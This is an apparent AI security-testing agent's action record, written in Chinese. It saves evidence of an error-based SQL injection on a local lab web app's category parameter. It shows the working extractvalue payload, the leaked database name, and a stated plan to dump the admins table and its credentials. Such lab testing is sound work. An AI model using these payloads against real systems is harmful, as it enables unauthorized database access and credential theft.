# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"主体: http://127.0.0.1:32838/ index.php category 参数。动作: GET /?category=Tech' 报 SQL 语法错误回显；Tech' AND extractvalue(1,concat(0x7e,(SELECT database())))-- - 返回 \"Error in query: XPATH syntax error: '~blogDB'\"。观测: 单引号字符型注入 + 错误回显，当前库 blogDB；原查询列数=1（ORDER BY 2 报错，ORDER BY 1 正常），UNION 行未渲染，改用 extractvalue/updatexml 报错提取。控制含义: 后续用报错注入逐步 dump admins 表与凭据。","evidence_id":"sqli-blogdb-confirmed","identifier":"save_sqli_evidence"}
```

